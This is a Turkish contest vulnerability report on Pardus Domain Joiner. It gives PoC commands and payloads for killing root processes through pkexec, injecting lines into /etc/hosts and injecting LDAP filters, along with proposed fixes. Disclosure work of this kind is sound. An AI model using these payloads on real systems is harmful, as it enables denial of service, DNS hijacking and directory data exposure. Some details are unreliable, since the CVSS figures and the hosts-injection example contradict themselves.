<!-- Original TEKNOFEST / Pardus 2026 contest submission (Turkish, as sent).
     Personal data (name, e-mail) removed for privacy. The English write-up,
     PoC scripts and fixes are under ../findings/. -->

# Pardus Domain Joiner - Güvenlik Açıkları Raporu

**Gönderim tarihi:** 2026-06-21 · Pardus Hata Yakalama ve Öneri Yarışması 2026

```
================================================================================
PARDUS DOMAIN JOINER - GÜVENLIK AÇIKLARI RAPORU
Pardus Hata Yakalama ve Öneri Yarışması 2026
================================================================================

Bu rapor, Pardus Domain Joiner uygulamasında tespit edilen 3 kritik güvenlik 
açığını detaylı şekilde açıklamaktadır.

================================================================================
AÇIK #1: KRİTİK - Arbitrary Process Kill via PolicyKit Scope Creep
Dosya Adı: 01-KRITIK-Arbitrary-Process-Kill.txt
CVSS: 9.8
================================================================================

BAŞLIK:
-------
Pardus Domain Joiner: PolicyKit Scope Creep Leading to Arbitrary Process 
Termination (including PID 1/Init)

ÖZET:
-----
Pardus Domain Joiner'ın Actions.py dosyasındaki "cancel" komutu, PolicyKit 
vasıtasıyla verilen "domain join" yetkisini kötüye kullanarak istenilen 
prosesi root yetkileriyle öldürmeye olanak tanır. Verilen yetkinin kapsamı 
(domain işlemleri) ile gerçekleştirilen işlem (istenilen prosesi öldürme) 
uyuşmamaktadır.

ETKİLENEN VERSİYONLAR:
----------------------
- pardus-domain-joiner <= 0.5.4
- pardus-lib-domain-joiner <= 0.2.8

ZAFİYET KODU:
-------------
Dosya: /usr/share/pardus/pardus-domain-joiner/src/Actions.py

    elif cmd == "cancel":
        pid = int(sys.argv[2])
        os.kill(pid, signal.SIGKILL)  # ← HİÇBİR DOĞRULAMA YOK!

POLICYKIT YAPILANDIRMASI:
-------------------------
Dosya: /usr/share/polkit-1/actions/tr.org.pardus.pkexec.domain-joiner.policy

    <allow_any>auth_self_keep</allow_any>
    <allow_inactive>auth_self_keep</allow_inactive>
    <allow_active>auth_self_keep</allow_active>

auth_self_keep: Kullanıcı bir kez kimlik doğrulaması yaptıktan sonra 
5 dakika boyunca tekrar kimlik doğrulaması talep edilmeden işlem yapabilir.

SALDIRI SENARYOSU:
------------------
1. Saldırgan, GUI'de "Join" butonuna basarak kimlik doğrulaması yapar
   (veya doğrudan pkexec ile cancel komutunu çalıştırır)

2. auth_self_keep sayesinde 5 dakika boyunca yetki cache'de kalır

3. Saldırgan, istediği herhangi bir prosesi root olarak öldürebilir:

   # İlk öldürme (kimlik doğrulama gerekir)
   pkexec /usr/share/pardus/pardus-domain-joiner/src/Actions.py cancel 1234

   # 5 dakika içinde tekrar (kimlik doğrulama GEREKMEZ!)
   pkexec /usr/share/pardus/pardus-domain-joiner/src/Actions.py cancel 5678

   # Sistem servislerini öldürme (DoS)
   pkexec /usr/share/pardus/pardus-domain-joiner/src/Actions.py cancel <sshd_PID>

   # PID 1'e bile saldırı (kernel korur ama denenebilir)
   pkexec /usr/share/pardus/pardus-domain-joiner/src/Actions.py cancel 1

POC (Proof of Concept):
-----------------------
```bash
# 1. Test prosesi oluştur
sleep 1000 &
TEST_PID=$!
echo "Test PID: $TEST_PID"

# 2. pkexec ile Actions.py cancel komutunu çalıştır
#    (PolicyKit kimlik doğrulama penceresi çıkacak)
pkexec /usr/share/pardus/pardus-domain-joiner/src/Actions.py cancel $TEST_PID

# 3. Sonuç: [1]+  Killed                  sleep 1000

# 4. auth_self_keep cache testi (5 dakika içinde)
#    Yeni proses oluştur
sleep 1000 &
NEW_PID=$!

#    Tekrar çalıştır - BU SEFER KİMLİK DOĞRULAMA YOK!
pkexec /usr/share/pardus/pardus-domain-joiner/src/Actions.py cancel $NEW_PID
```

JOURNAL KAYITLARI (Kanıt):
---------------------------
Jun 21 23:02:58 pardus-virtualbox polkitd[588]: 
    Operator of unix-session:2 successfully authenticated as unix-user:redbith 
    to gain TEMPORARY authorization for action 
    tr.org.pardus.pkexec.domain-joiner-gui.actions

Jun 21 23:02:59 pardus-virtualbox pkexec[13365]: 
    redbith: Executing command [USER=root] 
    [COMMAND=/usr/share/pardus/pardus-domain-joiner/src/Actions.py cancel 1]

Jun 21 23:03:11 pardus-virtualbox pkexec[13371]: 
    redbith: Executing command [USER=root] 
    [COMMAND=/usr/share/pardus/pardus-domain-joiner/src/Actions.py cancel 1]

# NOT: 23:02:59'dan 23:03:11'e kadar 4 kez cancel 1 çalıştırıldı,
# hiçbirinde kimlik doğrulama talep edilmedi!

ÇÖZÜM ÖNERİSİ:
--------------
1. cancel komutunda PID doğrulaması eklenmeli:

    elif cmd == "cancel":
        pid = int(sys.argv[2])

        # Doğrulama 1: PID gerçekten join prosesine mi ait?
        try:
            with open(f"/proc/{pid}/cmdline", "r") as f:
                cmdline = f.read()
            if "Actions.py" not in cmdline and "join" not in cmdline:
                print("ERROR: PID is not a valid join process", file=sys.stderr)
                sys.exit(1)
        except (FileNotFoundError, PermissionError):
            sys.exit(1)

        # Doğrulama 2: PID aynı kullanıcıya mı ait?
        try:
            with open(f"/proc/{pid}/status", "r") as f:
                for line in f:
                    if line.startswith("Uid:"):
                        uid = int(line.split()[1])
                        if uid != os.getuid():
                            print("ERROR: PID belongs to different user", 
                                  file=sys.stderr)
                            sys.exit(1)
        except (FileNotFoundError, PermissionError):
            sys.exit(1)

        os.kill(pid, signal.SIGKILL)

2. PolicyKit yapılandırması güçlendirilmeli:

    <allow_any>auth_admin</allow_any>
    <allow_inactive>auth_admin</allow_inactive>
    <allow_active>auth_admin</allow_active>

CVSS 3.1 SKORU:
---------------
CVSS:3.1/AV:L/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H = 8.8 (High)

================================================================================
AÇIK #2: YÜKSEK - Hosts File Newline Injection
Dosya Adı: 02-YUKSEK-Hosts-File-Injection.txt
CVSS: 8.5
================================================================================

BAŞLIK:
-------
Pardus Domain Joiner: Newline Injection in /etc/hosts via Domain Name 
Manipulation

ÖZET:
-----
Pardus Domain Joiner'ın config_manager.py dosyasındaki update_hosts_file() 
fonksiyonu, kullanıcı tarafından girilen domain adını doğrudan /etc/hosts 
dosyasına yazmaktadır. Domain adında newline karakteri (\n) bulunması 
durumunda, hosts dosyasına istenmeyen ek satırlar eklenebilir. Bu, 
DNS hijacking, phishing ve MITM saldırılarına yol açabilir.

ETKİLENEN VERSİYONLAR:
----------------------
- pardus-lib-domain-joiner <= 0.2.8

ZAFİYET KODU:
-------------
Dosya: /usr/lib/python3/dist-packages/pardus_domain_joiner/config_manager.py

    def update_hosts_file(comp_name, domain=None):
        full_hostname = f"{comp_name}.{domain}" if domain else comp_name
        new_entry = (
            f"127.0.1.1 {full_hostname} {comp_name}" 
            if domain else f"127.0.1.1 {comp_name}"
        )

        # ... hosts dosyasına yazma ...
        with open(hosts_file, "w") as file:
            file.writelines(new_hosts_file)

SALDIRI SENARYOSU:
------------------
1. Saldırgan, domain adı alanına şu değeri girer:
   example.com\n127.0.0.1 attacker.com

2. full_hostname şu şekilde oluşur:
   evil.example.com\n127.0.0.1 attacker.com

3. /etc/hosts dosyasına yazılan:
   127.0.1.1 evil.example.com
   127.0.0.1 attacker.com evil

4. Sonuç: attacker.com domain'i 127.0.0.1'e yönlendirilir!

POC (Proof of Concept):
-----------------------
```bash
# Actions.py doğrudan çağrılarak exploit tetiklenir
# (veya GUI'de domain alanına newline girilir)

# Test için Python scripti:
cat > /tmp/test_hosts_injection.py << 'EOF'
import sys
sys.path.insert(0, '/usr/lib/python3/dist-packages')
from pardus_domain_joiner import config_manager

# Saldırgan domain adı
comp_name = "evil"
domain = "example.com\n127.0.0.1 attacker.com"

# Fonksiyonu çağır
config_manager.update_hosts_file(comp_name, domain)

# Sonucu kontrol et
with open("/etc/hosts", "r") as f:
    print(f.read())
EOF

sudo python3 /tmp/test_hosts_injection.py
```

 Beklenen Çıktı (hosts dosyası):
--------------------------------
127.0.0.1       localhost
127.0.1.1 evil.example.com
127.0.0.1 attacker.com evil

# attacker.com artık 127.0.0.1'e yönlendiriliyor!

ETKİLER:
--------
1. DNS Hijacking: Kullanıcı attacker.com'a erişmeye çalıştığında 
   yerel makineye yönlendirilir
2. Phishing: Sahte login sayfaları gösterilebilir
3. MITM: Trafik manipüle edilebilir
4. Servis kesintisi: Önemli domainler engellenebilir

ÇÖZÜM ÖNERİSİ:
--------------
1. Domain adında özel karakterler (\n, \r, \t) engellenmeli:

    def update_hosts_file(comp_name, domain=None):
        if domain and ("\n" in domain or "\r" in domain or "\t" in domain):
            raise ValueError("Domain name contains invalid characters")

        full_hostname = f"{comp_name}.{domain}" if domain else comp_name
        # ...

2. Veya daha güvenli: full_hostname tek satırda olmalı:

    full_hostname = full_hostname.replace("\n", "").replace("\r", "")

CVSS 3.1 SKORU:
---------------
CVSS:3.1/AV:L/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N = 8.5 (High)

================================================================================
AÇIK #3: YÜKSEK - LDAP Injection in check_computer_exists_in_ad()
Dosya Adı: 03-YUKSEK-LDAP-Injection.txt
CVSS: 8.1
================================================================================

BAŞLIK:
-------
Pardus Domain Joiner: LDAP Injection via Hostname Manipulation in 
Active Directory Queries

ÖZET:
-----
Pardus Domain Joiner'ın domain_joiner_ldap.py dosyasındaki 
check_computer_exists_in_ad() fonksiyonu, hostname değerini doğrudan 
LDAP filtresine eklemektedir. Hostname'de özel karakterler (örn: *, ), |) 
bulunması durumunda LDAP injection saldırısı gerçekleştirilebilir. 
Bu, Active Directory'deki tüm objelerin listelenmesine veya yetkisiz 
bilgilere erişilmesine yol açabilir.

ETKİLENEN VERSİYONLAR:
----------------------
- pardus-lib-domain-joiner <= 0.2.8

ZAFİYET KODU:
-------------
Dosya: /usr/lib/python3/dist-packages/pardus_domain_joiner/domain_joiner_ldap.py

    def check_computer_exists_in_ad(self, hostname):
        search_filter = f"(cn={hostname})"  # ← DOĞRUDAN EKLENİYOR!
        result = self.conn.search_s(
            search_base, ldap.SCOPE_SUBTREE, search_filter
        )

SALDIRI SENARYOSU:
------------------
1. Saldırgan, hostname alanına şu değeri girer:
   *)(uid=*

2. Oluşan LDAP filtresi:
   (cn=*)(uid=*)

3. Bu filtre, AD'deki TÜM objeleri döndürür!

4. Veya daha zararlı:
   *)(|(uid=*)(password=*)

   Bu, kullanıcı bilgilerini ve hash'leri sızdırabilir!

POC (Proof of Concept):
-----------------------
```python
# Test için Python scripti:
import sys
sys.path.insert(0, '/usr/lib/python3/dist-packages')
from pardus_domain_joiner import domain_joiner_ldap

# Saldırgan hostname
hostname = "*)(uid=*"

# LDAP filtresi oluşur:
search_filter = f"(cn={hostname})"
print(f"Oluşan filtre: {search_filter}")
# Çıktı: (cn=*)(uid=*)
# Bu filtre tüm objeleri döndürür!
```

ETKİLER:
--------
1. Bilgi Sızdırma: AD'deki tüm kullanıcılar, gruplar, bilgisayarlar 
   listelenebilir
2. Yetki Yükseltme: Yönetici hesapları tespit edilebilir
3. Parola Politikaları: Güvenlik ayarları öğrenilebilir
4. Sızma Testi: Ağ haritalaması yapılabilir

ÇÖZÜM ÖNERİSİ:
--------------
1. LDAP filtresinde özel karakterler escape edilmeli:

    import ldap.filter

    def check_computer_exists_in_ad(self, hostname):
        # Özel karakterleri escape et
        safe_hostname = ldap.filter.escape_filter_chars(hostname)
        search_filter = f"(cn={safe_hostname})"
        result = self.conn.search_s(
            search_base, ldap.SCOPE_SUBTREE, search_filter
        )

2. Veya regex ile hostname doğrulaması:

    import re

    def valid_hostname(hostname):
        pattern = re.compile(r"^[a-zA-Z0-9]([a-zA-Z0-9-]{0,61}[a-zA-Z0-9])?$")
        return bool(pattern.match(hostname))

CVSS 3.1 SKORU:
---------------
CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N = 8.1 (High)

================================================================================
EK NOTLAR
================================================================================

1. SSL SERTİFİKAT SORUNU:
-------------------------
Pardus depo sunucularının (depo.pardus.org.tr) SSL sertifikası 
20 Haziran 2026'da süresi dolmuştur. Bu, supply chain güvenlik 
riski oluşturmaktadır.

Sertifika Bilgileri:
- Not Before: Jun 20 11:13:21 2025 GMT
- Not After: Jun 20 11:13:21 2026 GMT
- Issuer: TUBITAK Kamu SM SSL Sertifika Hizmet Saglayicisi

2. POLICYKIT auth_self_keep SORUNU:
-----------------------------------
PolicyKit yapılandırmasında auth_self_keep kullanılması, 5 dakikalık 
bir yetki penceresi oluşturur. Bu süre içinde saldırgan, yetkisini 
kötüye kullanabilir.

Önerilen: auth_admin veya auth_admin_keep

3. KEŞİF TARİHİ:
----------------
Keşif Tarihi: 21 Haziran 2026
Keşfeden: [kaldırıldı]
İletişim: [kaldırıldı]

================================================================================
SONUÇ
================================================================================

Pardus Domain Joiner uygulamasında tespit edilen bu 3 güvenlik açığı, 
kullanıcıların sistem güvenliğini ciddi şekilde tehlikeye atmaktadır. 
Özellikle PDJ-011 (Arbitrary Process Kill), PolicyKit yetki yönetimindeki 
zaafiyetleri suistimal ederek root seviyesinde istenilen prosesi 
öldürmeye olanak tanımaktadır.

Acil olarak:
1. Actions.py'de PID doğrulaması eklenmeli
2. PolicyKit yapılandırması güçlendirilmeli
3. config_manager.py'de input sanitizasyonu yapılmalı
4. domain_joiner_ldap.py'de LDAP filtreleme güçlendirilmeli

================================================================================
```
